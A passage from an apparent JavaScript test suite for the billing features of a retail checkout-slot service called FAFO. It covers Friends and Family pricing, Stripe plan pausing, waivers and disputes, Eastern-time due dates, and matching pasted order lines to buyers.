    assert.ok(view.includes(`Friends and Family always pay $5 per checkout, whatever the order's amount, with no plan to pick; Submit is off for them only while a checkout is overdue or a payment is disputed with their bank. Charge makes them pay like any buyer approved after payments began: ${TIER_WORDS} ($10 when FAFO can't tell an order's amount), for checkouts from then on.`));
    const fam = await billPost(billLink, { action: "family", key: tessHash, b });
    assert.equal(fam.status, 303);
    assert.match(fam.location, new RegExp(`^/billing/list/[^?]+\\?t=[^&]+&b=${b}&done=`));
    assert.equal(doneOf(fam.location), "They're Friends and Family now: $5 per checkout (what Friends and Family always pay) from now on, with no plan to pick. Stripe stopped charging their monthly plan.");
    assert.deepEqual(sub2.pause_collection, { behavior: "void" });
    // Their checkouts from before stay on their invoice (now that Friends and Family pay too), at what they were billed.
    const st = await billOf(tessKey);
    assert.deepEqual([st.exempt, st.family, st.plan, st.nextPlan, st.plans, st.block, st.sub.paused, st.prices.checkout], [null, true, "checkout", null, ["checkout"], null, true, 500]);
    assert.deepEqual([st.lines.find((l) => l.orderNo === "TB-4001").state, st.owed], ["due", 1000], "at the $10 it was billed at");
    for (const body of [{ kind: "monthly", extras: 0, on: 2 }, { kind: "extras", extras: 1, on: 2 }])
      assert.deepEqual(await checkout(tessKey, body), { status: 409, body: { error: "Friends and Family pay per checkout." } }, JSON.stringify(body));
    assert.deepEqual(await (await api("/slots/limit", tessKey)).json().then((x) => [x.limit, x.canRequest, x.plan]), [20, true, undefined], "the limits you approved, not the paused plan's");
    // A paused plan never holds their checkouts, even with its month run out and a renewal not charged (Stripe voids those).
    // (An order three days ahead: today is still covered by the plan that ended today, as they paid for it.)
    const was = dbRows(`SELECT paid_through, invoice_status FROM billing_subs WHERE sub_id = '${sub2.id}'`)[0];
    sqlRun(`UPDATE billing_subs SET paid_through = ${Date.now() - 3 * DAY}, invoice_status = 'draft', synced_at = ${Date.now()} WHERE sub_id = '${sub2.id}'`);
    try {
      await alerts([billEv({ orderNo: "TB-FAM-1", at: new Date(Date.now() + 3 * DAY).toISOString().slice(0, 10) })]);
      const l = await lineOf(tessKey, "TB-FAM-1");
      assert.deepEqual([l.state, l.amount], ["due", 500], "due at their price, not on hold");
    } finally {
      sqlRun(`UPDATE billing_subs SET paid_through = ${was.paid_through}, invoice_status = '${was.invoice_status}' WHERE sub_id = '${sub2.id}'`);
      sqlRun("DELETE FROM billing_line_basis WHERE line_id IN (SELECT id FROM billing_lines WHERE order_no = 'TB-FAM-1')");
      sqlRun("DELETE FROM billing_lines WHERE order_no = 'TB-FAM-1'");
    }
    const charge = await billPost(billLink, { action: "charge", key: tessHash, b });
    assert.equal(doneOf(charge.location), `They're charged now, like any buyer approved after payments began: ${TIER_WORDS} ($10 when FAFO can't tell an order's amount), for checkouts from now on. Stripe charges their monthly plan again.`);
    assert.equal(sub2.pause_collection, null);
    const charged = await billOf(tessKey);
    assert.deepEqual([charged.exempt, charged.family, charged.plan, charged.plans], [null, false, "monthly", ["checkout", "monthly"]], "their monthly plan again");
    // As if that was two days ago, so the checkouts below (dated today) are from after it.
    sqlRun(`UPDATE billing_people SET charge_from = charge_from - ${2 * 86400000} WHERE key_hash = '${tessHash}'`);
    stripeFails.push({ path: new RegExp(`^/v1/subscriptions/${sub2.id}$`), method: "POST", status: 400, error: { type: "invalid_request_error", message: "Sample refusal." } });
    const refused = await billPost(billLink, { action: "family", key: tessHash, b });
    assert.equal(errOf(refused.location), "Stripe said no: Sample refusal.");
    assert.equal((await billOf(tessKey)).family, false, "unchanged");
    assert.equal((await billPost(billLink.replace(/t=[^&]+/, "t=wrong"), { action: "family", key: tessHash })).status, 404, "a wrong token changes nothing");
  });
  await test("moved from Friends and Family to Charge: billed for checkouts from then on, never for ones from while they weren't charged", async () => {
    const vicHash = hashOf(vicKey), b = vicHash.slice(0, 16), dayOf = (ms) => new Date(ms).toISOString().slice(0, 10);
    const acct = dbRows(`SELECT email FROM accounts WHERE key_hash = '${vicHash}' AND store = 'target' AND profile = 'Vic Fam'`)[0].email;
    // Their slots went out five days ago (an account given them, and one of their own), while they were Friends and Family.
    sqlRun(`UPDATE accounts SET assigned_at = assigned_at - ${5 * 86400000}, sent_at = sent_at - ${5 * 86400000} WHERE key_hash = '${vicHash}'`);
    sqlRun(`UPDATE billing_accounts SET sent_at = sent_at - ${5 * 86400000} WHERE key_hash = '${vicHash}'`);
    const fam = await billOf(vicKey);
    assert.deepEqual([fam.family, fam.plan], [true, "checkout"]);
    assert.deepEqual(dbRows(`SELECT plan FROM billing WHERE key_hash = '${vicHash}' AND mode = 'live'`), [], "they never picked a plan: they had none to pick");
    assert.equal(doneOf((await billPost(billLink, { action: "charge", key: vicHash, b })).location), `They're charged now, like any buyer approved after payments began: ${TIER_WORDS} ($10 when FAFO can't tell an order's amount), for checkouts from now on.`);
    const charged = dbRows(`SELECT charge_from FROM billing_people WHERE key_hash = '${vicHash}'`)[0].charge_from;
    assert.ok(Math.abs(charged - Date.now()) < 120000);
    assert.deepEqual(dbRows(`SELECT plan FROM billing WHERE key_hash = '${vicHash}' AND mode = 'live'`), [{ plan: "checkout" }], "charged, they're on pay per checkout, as they were");
    const now = await billOf(vicKey);
    assert.deepEqual([now.exempt, now.family, now.plan, now.block], [null, false, "checkout", null], "never left with no plan, which would turn Submit off");
    await billPost(billLink, { action: "charge", key: vicHash, b });
    assert.equal(dbRows(`SELECT charge_from FROM billing_people WHERE key_hash = '${vicHash}'`)[0].charge_from, charged, "charging again keeps when");
    const before = dayOf(Date.now() - 2 * 86400000), after = dayOf(Date.now() + 2 * 86400000);
    await alerts([billEv({ account: acct, orderNo: "VC-OLD", at: before, stage: "shipped" }), billEv({ account: acct, orderNo: "VC-NEW", at: after })]);
    const st = await billOf(vicKey);
    assert.deepEqual([st.exempt, st.lines.map((l) => l.orderNo)], [null, ["VC-NEW", "VF-1"]], "a later step of an order from before isn't billed (one billed while they were Friends and Family stays)");
    assert.equal(st.report.from, dayOf(charged + 14 * 3600000), "their FAFO reports orders from when they were charged on, not the five days before");
    const r = await (await api("/billing/checkouts", vicKey, { orders: [{ account: "vic.own@example.com", store: "target", orderNo: "VC-OWN-OLD", at: before, stage: "placed" }] })).json();
    assert.deepEqual([r.added, r.ignored], [0, 1]);
    // Yesterday: after payments began (two days back here) whatever the hour, before they were charged.
    assert.equal(errOf((await billPost(billLink, { action: "add", key: vicHash, b, store: "target", order: "VC-ADD-OLD", date: dayOf(Date.now() - 86400000) })).location),
      "Not added: from before you charged them (friends and family then).");
    await billPost(billLink, { action: "family", key: vicHash, b });
    const back = await billOf(vicKey);
    assert.deepEqual([back.exempt, back.family, back.plan], [null, true, "checkout"]);
  });
  await test("Billing page: waive and undo, mark paid, charge again, and answer disputes; what's owed again is due by the end of the Sunday after today, never earlier than it was", async () => {
    const b = tessHash.slice(0, 16), id = async (key, no) => (await lineOf(key, no)).id;
    const act = async (action, key, no) => billPost(billLink, { action, line: await id(key, no), b });
    assert.equal(doneOf((await act("waive", tessKey, "TB-4001")).location), "Waived.");
    assert.deepEqual([(await lineOf(tessKey, "TB-4001")).state, (await billOf(tessKey)).owed], ["waived", 0]);
    // Waived while it was overdue: undone, it's due again, not overdue at once.
    sqlRun(`UPDATE billing_lines SET due_at = ${pastDue()} WHERE order_no = 'TB-4001'`);
    let t0 = Date.now();
    const undone = doneOf((await act("unwaive", tessKey, "TB-4001")).location);
    let t1 = Date.now(), l = await lineOf(tessKey, "TB-4001");
    assert.deepEqual([l.state, dueNowIn(t0, t1, l.dueAt), undone], ["due", true, `Waive undone: it's owed again, due ${DUE.dueWords(l.dueAt)}.`]);
    assert.match(undone, /^Waive undone: it's owed again, due Sunday, [A-Z][a-z]{2} \d{1,2}\.$/);
    assert.equal(doneOf((await act("mark-paid", tessKey, "TB-4001")).location), "Marked paid.");
    assert.equal((await lineOf(tessKey, "TB-4001")).state, "paid");
    assert.equal(dbRows("SELECT pay_id FROM billing_lines WHERE order_no = 'TB-4001'")[0].pay_id, "manual");
    assert.equal(errOf((await act("waive", tessKey, "TB-4001")).location), "That checkout changed meanwhile, so nothing was done.");
    // TB-1002 still has the due date its order gave it. That order is dated `today`, the UTC date: from Saturday 19:00 Eastern
    // (20:00 in daylight time) to midnight it's already Sunday in UTC, so its due date is the Sunday after that one, a week
    // after the Sunday after today in Eastern time, and Charge again keeps it.
    const was = dueFor(today, (await lineOf(tessKey, "TB-1002")).createdAt);
    t0 = Date.now();
    const again = doneOf((await act("charge-again", tessKey, "TB-1002")).location);
    t1 = Date.now(); l = await lineOf(tessKey, "TB-1002");
    assert.deepEqual([l.state, dueNowIn(t0, t1, l.dueAt, was), again], ["due", true, `It's owed again, due ${DUE.dueWords(l.dueAt)}.`]);
    await act("waive", tessKey, "TB-1002");
    // One due later than that already keeps its date when the waive is undone.
    const later = dueLater();
    sqlRun(`UPDATE billing_lines SET due_at = ${later} WHERE order_no = 'TB-1002'`);
    assert.equal(doneOf((await act("unwaive", tessKey, "TB-1002")).location), `Waive undone: it's owed again, due ${DUE.dueWords(later)}.`);
    assert.match(DUE.dueWords(later), /^Sunday, [A-Z][a-z]{2} \d{1,2}$/);
    assert.equal((await lineOf(tessKey, "TB-1002")).dueAt, later);
    // And when it's charged again after the store canceled it (Charge again never makes it due earlier either).
    sqlRun(`UPDATE billing_lines SET canceled_at = ${Date.now()}, cancel_src = 'alert' WHERE order_no = 'TB-1002'`);
    assert.equal((await lineOf(tessKey, "TB-1002")).state, "canceled");
    assert.equal(doneOf((await act("charge-again", tessKey, "TB-1002")).location), `It's owed again, due ${DUE.dueWords(later)}.`);
    const charged = await lineOf(tessKey, "TB-1002");
    assert.deepEqual([charged.state, charged.dueAt], ["due", later], "it keeps its later date");
    await act("waive", tessKey, "TB-1002");
    // One their monthly plan covered once its payment went through was never owed: no Charge again.
    const view = unescape(await (await fetchOnce(`${billLink}&b=${b}`)).text()), covered = await id(tessKey, "TB-6001");
    assert.ok(/Target #TB-6001[\s\S]*?Covered by their monthly plan<\/span><\/td><td>\$10<br><span style="font-size:12px">on about \$53\.79 before tax \(from the \$59\.98 total\)<\/span><\/td><td class="act"><\/td>/.test(view), view.slice(0, 3000));
    assert.ok(!view.includes(`name="line" value="${covered}"`), "no button for it");
    assert.equal(errOf((await act("charge-again", tessKey, "TB-6001")).location), "That checkout changed meanwhile, so nothing was done.");
    assert.equal((await lineOf(tessKey, "TB-6001")).state, "canceled");
    const ub = umaHash.slice(0, 16);
    t0 = Date.now();
    const keep = await billPost(billLink, { action: "dispute-keep", line: await id(umaKey, "UO-1"), b: ub });
    t1 = Date.now();
    const kept = await lineOf(umaKey, "UO-1");
    assert.equal(kept.state, "due"); assert.ok(dueNowIn(t0, t1, kept.dueAt), "due by the end of the Sunday after today, as it was overdue");
    assert.equal(doneOf(keep.location), `Kept: it's owed, due ${DUE.dueWords(kept.dueAt)}.`);
    const report = await api("/billing/checkouts", umaKey, { orders: [{ account: "both.own@example.com", store: "target", orderNo: "UO-5", at: today, stage: "placed" }] });
    assert.equal((await report.json()).added, 1);
    await api("/billing/dispute", umaKey, { id: await id(umaKey, "UO-5"), note: "" });
    assert.match(doneOf((await billPost(billLink, { action: "dispute-waive", line: await id(umaKey, "UO-5"), b: ub })).location), /^Waived: not their checkout/);
    assert.equal((await lineOf(umaKey, "UO-5")).state, "waived");
    const html = unescape(await (await fetchOnce(`${billLink}&b=${ub}`)).text());
    assert.ok(html.includes("“Not a slot I sent from FAFO” · you kept it") && html.includes('value="clear-hold">Clear dispute hold<'), html.slice(0, 3000));
    assert.equal(doneOf((await billPost(billLink, { action: "clear-hold", key: umaHash, b: ub })).location), "Hold cleared: they can submit again.");
    assert.equal((await billOf(umaKey)).block, null);
  });
  let wesKey;
  await test("Billing page: Add a checkout puts one on a buyer's invoice, a Friends and Family one's at their price, never the owner's own FAFO's, with its note", async () => {
    const ub = umaHash.slice(0, 16);
    const add = await billPost(billLink, { action: "add", key: umaHash, b: ub, store: "target", order: "own-9001", date: today, item: "Sample ETB", note: "from the log" });
    assert.equal(doneOf(add.location), "Added Target #OWN-9001 to their invoice.");
    const l = await lineOf(umaKey, "OWN-9001");
    assert.deepEqual([l.source, l.item, l.state, l.orderAt], ["owner", "Sample ETB · from the log", "due", today]);
    assert.equal(errOf((await billPost(billLink, { action: "add", key: umaHash, b: ub, store: "target", order: "OWN-9001", date: today })).location), "Not added: already on the invoice.");
    assert.equal(errOf((await billPost(billLink, { action: "add", key: tessHash, store: "target", order: "OWN-9003", date: today })).location), "Not added: monthly plan, not billed.");
    wesKey = await newBuyer("wes");
    await api("/billing/plan", wesKey, { plan: "checkout" });
    assert.equal(errOf((await billPost(billLink, { action: "add", key: hashOf(wesKey), store: "target", order: "OWN-9001", date: today })).location), "Not added: on another buyer's invoice.", "one order, one buyer");
    // Another buyer's own report of an order number is only their word: it doesn't keep it off this buyer's invoice.
    assert.equal((await (await api("/billing/checkouts", umaKey, { orders: [{ account: "both.own@example.com", store: "target", orderNo: "UO-SHARED-1", at: today, stage: "placed" }] })).json()).added, 1);
    assert.equal(doneOf((await billPost(billLink, { action: "add", key: hashOf(wesKey), store: "target", order: "UO-SHARED-1", date: today })).location), "Added Target #UO-SHARED-1 to their invoice.");
    assert.equal(doneOf((await billPost(billLink, { action: "add", key: hashOf(ginaKey), store: "target", order: "OWN-9002", date: today })).location), "Added Target #OWN-9002 to their invoice.");
    assert.deepEqual(await lineOf(ginaKey, "OWN-9002").then((x) => [x.amount, x.state, x.source]), [500, "due", "owner"], "Friends and Family, at their price");
    assert.equal(errOf((await billPost(billLink, { action: "add", key: hashOf(bobKey), store: "target", order: "OWN-9004", date: today })).location), "Not added: your FAFO.");
    const bob = await billOf(bobKey);
    assert.deepEqual([bob.exempt, bob.lines, bob.owed], ["owner", [], 0], "the owner's own FAFO is never billed");
    assert.equal(errOf((await billPost(billLink, { action: "add", key: umaHash, store: "target", order: "", date: today })).location), "Fill in the order number and its date.");
  });
  await test("Friends and Family with a checkout overdue: Submit is off (402 overdue), never for want of a plan", async () => {
    const ginaHash = hashOf(ginaKey), gb = ginaHash.slice(0, 16);
    sqlRun(`UPDATE billing_lines SET due_at = ${pastDue()} WHERE order_no = 'OWN-9002'`);
    const st = await billOf(ginaKey);
    assert.deepEqual([st.family, st.plan, st.block], [true, "checkout", { reason: "overdue", text: "1 checkout overdue: $5." }]);
    const r = await submit(ginaKey, [ownFile([["Gina Late", "gina.late@example.com"]]), loginsFile(["gina.late@example.com"])], { name: "Gina", on: 3 });
    assert.equal(r.status, 402);
    assert.deepEqual(await r.json(), { error: "1 checkout overdue: $5.", billing: { reason: "overdue", due: 500, overdue: 500, n: 1 } });
    assert.equal(doneOf((await billPost(billLink, { action: "mark-paid", line: (await lineOf(ginaKey, "OWN-9002")).id, b: gb })).location), "Marked paid.");
    assert.equal((await billOf(ginaKey)).block, null);
  });
  await test("due dates: the end of the Sunday after the order, in Eastern time across daylight saving time; a Sunday's is the next one; a late one's is the Sunday after the day it's written, never overdue as it arrives", async () => {
    const wb = hashOf(wesKey).slice(0, 16);
    const add = async (order, date) => { assert.equal(doneOf((await billPost(billLink, { action: "add", key: hashOf(wesKey), b: wb, store: "target", order, date })).location), `Added Target #${order} to their invoice.`); return lineOf(wesKey, order); };
    // The week clocks go forward (the second Sunday of March) and the week they go back (the first Sunday of November), next
    // year, so always ahead. A Sunday's end is 03:59:59.999 UTC the next day in daylight saving time (EDT), 04:59:59.999 in EST.
    const edt = (d) => `${DUE.addDays(d, 1)}T03:59:59.999Z`, est = (d) => `${DUE.addDays(d, 1)}T04:59:59.999Z`;
    const cases = [["DST-SPRING", DUE.addDays(DST_SPRING, -1), edt(DST_SPRING)], ["DST-SUNDAY", DST_SPRING, edt(DUE.addDays(DST_SPRING, 7))],
      ["DST-EDT", DUE.addDays(DST_FALL, -8), edt(DUE.addDays(DST_FALL, -7))], ["DST-FALL", DUE.addDays(DST_FALL, -1), est(DST_FALL)],
      ["DST-FALL-SUN", DST_FALL, est(DUE.addDays(DST_FALL, 7))]];
    assert.deepEqual([new Date(Date.parse(DST_SPRING)).getUTCDay(), new Date(Date.parse(DST_FALL)).getUTCDay(), DST_SPRING.slice(5, 8), DST_FALL.slice(5, 8)], [0, 0, "03-", "11-"]);
    assert.ok(DST_SPRING.slice(8) >= "08" && DST_SPRING.slice(8) <= "14" && DST_FALL.slice(8) <= "07", `${DST_SPRING}, ${DST_FALL}`);
    for (const [order, date, due] of cases) {
      const l = await add(order, date);
      assert.equal(new Date(l.dueAt).toISOString(), due, `${date}: its Sunday's end, Eastern`);
      assert.equal(l.dueAt, DUE.sundayEndAfter(date));
    }
    // A late one: placed ten days ago (its own Sunday has passed), added today.
    const since = dbRows("SELECT v FROM billing_config WHERE k = 'on_since:live'")[0].v, tenDays = new Date(Date.now() - 10 * DAY).toISOString().slice(0, 10);
    sqlRun(`UPDATE billing_config SET v = '${Date.now() - 20 * DAY}' WHERE k = 'on_since:live'`);
    try {
      const l = await add("LATE-1", tenDays);
      assert.equal(l.dueAt, DUE.dueNow(l.createdAt), "the Sunday after the day it was written");
      assert.deepEqual([l.state, l.dueAt > l.createdAt], ["due", true], "never overdue as it arrives");
    } finally { sqlRun(`UPDATE billing_config SET v = '${since}' WHERE k = 'on_since:live'`); }
    // And a late order alert (yesterday's, today) for Friends and Family.
    const vicAcct = dbRows(`SELECT email FROM accounts WHERE key_hash = '${hashOf(vicKey)}' AND store = 'target' AND profile = 'Vic Fam'`)[0].email, yesterday = new Date(Date.now() - DAY).toISOString().slice(0, 10);
    await alerts([billEv({ account: vicAcct, orderNo: "VF-LATE", at: yesterday })]);
    const v = await lineOf(vicKey, "VF-LATE");
    assert.deepEqual([v.amount, v.state, v.dueAt], [500, "due", dueFor(yesterday, v.createdAt)]);
    assert.ok(v.dueAt > v.createdAt);
    const html = unescape(await (await fetchOnce(`${billLink}&b=${wb}`)).text());
    const springText = DUE.dueText(Date.parse(edt(DST_SPRING))), fallText = DUE.dueText(Date.parse(est(DST_FALL)));
    assert.deepEqual([springText, fallText], [`Sun, Mar ${Number(DST_SPRING.slice(8))}`, `Sun, Nov ${Number(DST_FALL.slice(8))}`]);
    assert.ok(html.includes("Target #DST-SPRING") && new RegExp(`#DST-SPRING[\\s\\S]*?due ${springText}<`).test(html) && new RegExp(`#DST-FALL<[\\s\\S]*?due ${fallText}<`).test(html),
      "the Billing page names each one's Sunday");
  });
  await test("an order on an account given out that evening is billed and pasted to its buyer: the day it was given out is an Eastern day, as due dates are, so a US evening after midnight UTC still counts; the day before doesn't, nor one given out after midnight Eastern", async () => {
    // Two accounts given to Uma (pay per checkout), as the list gives them: at 01:00 UTC on today's Eastern day, which is
    // 20:00 Eastern the evening before (21:00 in daylight time), and a moment after midnight Eastern today. An order's day is
    // the local one of the owner's FAFO. Until 2026-11-18 the worker counted the day given out in UTC, so the first one's
    // orders that evening went unbilled, and the Billing page's Paste found no one for them.
    const T = DUE.etDay(Date.now()), D = DUE.addDays(T, -1), evening = Date.parse(T + "T01:00:00Z"), night = DUE.etMidnight(T) + 1;
    assert.deepEqual([DUE.etDay(evening), DUE.etDay(night), evening <= Date.now()], [D, T, true]);
    const given = [["uma.evening@example.com", "Uma Evening", evening], ["uma.night@example.com", "Uma Night", night]], nos = ["UE-0", "UE-1", "UN-1", "UN-2"];
    sqlRun(`INSERT INTO accounts (store, email, email_norm, password, added_at, offer_id, key_hash, key_last4, batch, store_name, profile, assigned_at, sent_at) VALUES ${given.map(([e, p, t]) =>
      `('target', '${e}', '${e}', 'Sample-Pw-9', ${t}, 'test', '${umaHash}', '${umaKey.slice(-4)}', 'ue${rid().slice(0, 10)}', 'Target', '${p}', ${t}, ${t})`).join(", ")}`);
    // Billing as if it began weeks ago, so only the day each account was given out decides.
    const since = dbRows("SELECT v FROM billing_config WHERE k = 'on_since:live'")[0].v;
    sqlRun(`UPDATE billing_config SET v = '${Date.now() - 20 * DAY}' WHERE k = 'on_since:live'`);
    try {
      const a = await alerts([billEv({ account: "Uma.Evening@example.com", orderNo: "UE-1", at: D }), billEv({ account: "uma.evening@example.com", orderNo: "UE-0", at: DUE.addDays(D, -1) }),
        billEv({ account: "uma.night@example.com", orderNo: "UN-1", at: D }), billEv({ account: "uma.night@example.com", orderNo: "UN-2", at: T })]);
      assert.deepEqual([a.sent, a.unknown], [3, 1], "the alerts go as before: from the day before it was given out on");
      const ue = await lineOf(umaKey, "UE-1");
      assert.deepEqual(ue && [ue.source, ue.orderAt, ue.state, ue.profile], ["alert", D, "due", "Uma Evening"], "given out that evening, Eastern time: billed");
      assert.equal(await lineOf(umaKey, "UE-0"), undefined, "the day before it was given out");
      assert.equal(await lineOf(umaKey, "UN-1"), undefined, "given out after midnight Eastern: billed from that day on");
      assert.equal((await lineOf(umaKey, "UN-2")).orderAt, T);
      // The Billing page's Paste finds who had each one out that day the same way.
      const paste = [`Target UE-PASTE-1 uma.evening@example.com ${D}`, `Target UN-PASTE-1 uma.night@example.com ${D}`, `Target UN-PASTE-2 uma.night@example.com ${T}`].join("\n");
      const pv = await billPost(billLink, { action: "paste-preview", paste, store: "target", date: T });
      assert.equal(pv.status, 200);
      const found = (no, profile) => new RegExp(`#${no}[^<]*<\\/span><\\/td>\\s*<td>@uma · Uma<br><span[^>]*>${profile}<\\/span><\\/td>\\s*<td style="color:#5fd39a">Will add · `).test(pv.text);
      assert.ok(found("UE-PASTE-1", "Uma Evening"), pv.text.slice(-4000));
      assert.ok(/#UN-PASTE-1[^<]*<\/span><\/td>\s*<td><\/td>\s*<td>No slot out with this email on that date<\/td>/.test(pv.text), pv.text.slice(-4000));
      assert.ok(found("UN-PASTE-2", "Uma Night"), pv.text.slice(-4000));
      assert.equal(dbRows("SELECT COUNT(*) AS n FROM billing_lines WHERE order_no LIKE 'U_-PASTE-%'")[0].n, 0, "a preview writes nothing");
    } finally {
      sqlRun(`UPDATE billing_config SET v = '${since}' WHERE k = 'on_since:live'`);
      // Uma's invoice and accounts as they were, for the tests after this one.
      const list = nos.map((n) => `'${n}'`).join(", ");
      sqlRun(`DELETE FROM billing_line_basis WHERE line_id IN (SELECT id FROM billing_lines WHERE key_hash = '${umaHash}' AND order_no IN (${list}))`);
      sqlRun(`DELETE FROM billing_lines WHERE key_hash = '${umaHash}' AND order_no IN (${list})`);
      sqlRun(`DELETE FROM alerts WHERE key_hash = '${umaHash}' AND order_no IN (${list})`);
      sqlRun(`DELETE FROM accounts WHERE store = 'target' AND email_norm IN (${given.map(([e]) => `'${e}'`).join(", ")})`);
    }
  });
  await test("payments back on after the keys were gone: orders from before then aren't billed late", async () => {
    const yesterday = new Date(Date.now() - 86400000).toISOString().slice(0, 10), ub = umaHash.slice(0, 16);
    sqlRun(`INSERT INTO billing_config (k, v, updated_at) VALUES ('off_seen', '${Date.now() - 60000}', ${Date.now() - 60000})`);
    try {
      const st = await billOf(umaKey);
      const back = Number(dbRows("SELECT v FROM billing_config WHERE k = 'back_on:live'")[0].v);
      assert.ok(Math.abs(back - Date.now()) < 120000, "noted when they were back");
      assert.equal(st.report.from, new Date(back + 14 * 3600000).toISOString().slice(0, 10), "their FAFO reports from then");
      assert.equal(errOf((await billPost(billLink, { action: "add", key: umaHash, b: ub, store: "target", order: "OFF-GAP-1", date: yesterday })).location), "Not added: before billing started.");
      assert.equal((await (await adminGet("/admin/billing")).json()).backOn.live, back);
    } finally { sqlRun("DELETE FROM billing_config WHERE k IN ('off_seen', 'back_on:live')"); }
  });
  await test("Billing page: pasted success lines are matched to who had that email out, checked first, then added", async () => {
    // Uma's FAFO said the store canceled one of them already.
    const report = async (orders) => (await api("/billing/checkouts", umaKey, { orders: orders.map((o) => ({ account: "uma.one@example.com", store: "target", at: today, ...o })) })).json();
    assert.deepEqual(await report([{ orderNo: "UO-CXL-1", stage: "placed" }, { orderNo: "UO-CXL-1", stage: "canceled" }]), { ok: true, added: 1, canceled: 1, ignored: 0 });
    const later = new Date(Date.now() + 2 * 86400000).toISOString().slice(0, 10);
    const paste = [`✅ Success | Target | Sample Bundle | Order #PASTE-1001 | uma.one@example.com | ${today}`, `Success Target order 102003004005 ${tessAcct}`,
      `Success | Pokemon Center | Order #PASTE-1003 | nobody@example.com`, `Success | Target | uma.one@example.com | no number here`, `Target PASTE-1004 Both.Own@example.com ${today}`,
      `Target UG-PASTE-9 ${umaAcct} ${later}`, `Target UO-CXL-1 uma.one@example.com ${today}`].join("\n");
    const pv = await billPost(billLink, { action: "paste-preview", paste, store: "target", date: today });
    assert.equal(pv.status, 200, "a preview writes nothing");
    assert.ok(pv.text.includes("Will add") && pv.text.includes("Monthly plan, not billed") && pv.text.includes("No slot out with this email on that date") && pv.text.includes("No order number in this line"), pv.text.slice(0, 4000));
    assert.ok(/#UG-PASTE-9[^<]*<\/span><\/td>\s*<td><\/td>\s*<td>No slot out with this email on that date<\/td>/.test(pv.text), "an account they were given, after they pulled its slot");
    assert.ok(/#UO-CXL-1[^<]*<\/span><\/td>\s*<td>@uma · Uma<br><span[^>]*>Uma One<\/span><\/td>\s*<td>Canceled by the store, their FAFO said<\/td>/.test(pv.text), pv.text.slice(-3000));
    assert.ok(/<select name="pick4"[^>]*><option value="">Pick a buyer<\/option><option value="[0-9a-f]{64}">@tess · Tess · Tess Both<\/option><option value="[0-9a-f]{64}">@uma · Uma · Uma Both<\/option>/.test(pv.text)
      || /<select name="pick4"[^>]*><option value="">Pick a buyer<\/option><option value="[0-9a-f]{64}">@uma · Uma · Uma Both<\/option><option value="[0-9a-f]{64}">@tess · Tess · Tess Both<\/option>/.test(pv.text), "two had it out: pick one");
    assert.ok(pv.text.includes(">Add 1 checkout<"));
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM billing_lines WHERE order_no LIKE 'PASTE-%'")[0].n, 0);
    const add = await billPost(billLink, { action: "paste-add", paste, store: "target", date: today, pick4: umaHash });
    assert.equal(add.status, 303);
    assert.equal(doneOf(add.location), "Added 2 checkouts.");
    assert.equal(errOf(add.location), "5 lines weren't added (preview them to see why).");
    assert.deepEqual(dbRows("SELECT order_no, key_hash, source, acct_hash FROM billing_lines WHERE order_no LIKE 'PASTE-%' ORDER BY order_no"),
      [{ order_no: "PASTE-1001", key_hash: umaHash, source: "owner", acct_hash: acctOf("uma.one@example.com") }, { order_no: "PASTE-1004", key_hash: umaHash, source: "owner", acct_hash: acctOf("both.own@example.com") }]);
    assert.deepEqual(dbRows("SELECT source, cancel_src FROM billing_lines WHERE order_no = 'UO-CXL-1'"), [{ source: "buyer", cancel_src: "buyer" }], "still canceled, still their report");
    assert.ok(!JSON.stringify(dbRows("SELECT * FROM billing_lines")).includes("nobody@example.com"), "emails are never kept");
    // The store cancels one the owner pasted, on their own account: their FAFO says so, and it's free. One the owner added by
    // hand (no account of theirs) isn't theirs to cancel.
    assert.deepEqual(await report([{ orderNo: "PASTE-1001", stage: "canceled" }, { orderNo: "OWN-9001", stage: "canceled" }]), { ok: true, added: 0, canceled: 1, ignored: 1 });
    assert.deepEqual([(await lineOf(umaKey, "PASTE-1001")).state, (await lineOf(umaKey, "OWN-9001")).state], ["canceled", "due"]);
  });
  await test("Billing page: a Costco checkout (page 1.9.148: on the buyer's own Costco account) is pasted or added at Costco, never filed as Target", async () => {
    // Uma's Costco slot on her own account, as a 1.9.148 page sends it: its own store's files, none assigned.
    const costco = (f) => ({ ...f, store: "Costco", storeKey: "costco" });
    assert.equal((await submit(umaKey, [costco(ownFile([["Uma Costco", "uma.costco@example.com"]])), { ...costco(loginsFile(["uma.costco@example.com"])), storeKey: undefined }],
      { name: "Uma", on: 3 })).status, 200);
    assert.deepEqual(dbRows(`SELECT store, store_name FROM billing_accounts WHERE key_hash = '${umaHash}' AND acct_hash = '${acctOf("uma.costco@example.com")}'`), [{ store: "costco", store_name: "Costco" }]);
    const ub = umaHash.slice(0, 16);
    const view = unescape(await (await fetchOnce(`${billLink}&b=${ub}`)).text()), list = unescape(await (await fetchOnce(billLink)).text());
    for (const html of [view, list]) assert.ok(html.includes('<select name="store"><option value="target" selected>Target</option><option value="pokemoncenter">Pokémon Center</option><option value="costco">Costco</option></select>'), html.slice(0, 3000));
    // A line naming Costco, one naming no store with Costco picked, and one naming no store with Target picked whose email
    // only says costco: the email never names the store, so that one is looked for at Target, where nothing was out.
    const paste = [`✅ Success | Costco | Sample Bundle | Order #CO-PASTE-1 | uma.costco@example.com | ${today}`, `CO-PASTE-2 uma.costco@example.com ${today}`].join("\n");
    const pv = await billPost(billLink, { action: "paste-preview", paste, store: "costco", date: today });
    assert.ok(/Costco · #CO-PASTE-1 · [^<]*<\/span><\/td>\s*<td>@uma · Uma<br><span[^>]*>Uma Costco<\/span><\/td>\s*<td style="color:#5fd39a">Will add · \$10 · amount not known<\/td>/.test(pv.text), pv.text.slice(-3000));
    assert.ok(/Costco · #CO-PASTE-2 · [^<]*<\/span><\/td>\s*<td>@uma · Uma<br>/.test(pv.text));
    assert.ok(pv.text.includes('<input type="hidden" name="store" value="costco">'));
    const tgt = await billPost(billLink, { action: "paste-preview", paste: `CO-PASTE-3 uma.costco@example.com ${today}`, store: "target", date: today });
    assert.ok(/Target · #CO-PASTE-3 · [^<]*<\/span><\/td>\s*<td><\/td>\s*<td>No slot out with this email on that date<\/td>/.test(tgt.text), tgt.text.slice(-2000));
    const named = await billPost(billLink, { action: "paste-preview", paste: `Success Costco CO-PASTE-1 uma.costco@example.com ${today}`, store: "target", date: today });
    assert.ok(/Costco · #CO-PASTE-1 · [^<]*<\/span><\/td>\s*<td>@uma · Uma<br>/.test(named.text), "a line naming Costco, with Target picked");
    const add = await billPost(billLink, { action: "paste-add", paste, store: "costco", date: today });
    assert.deepEqual([doneOf(add.location), errOf(add.location)], ["Added 2 checkouts.", null]);
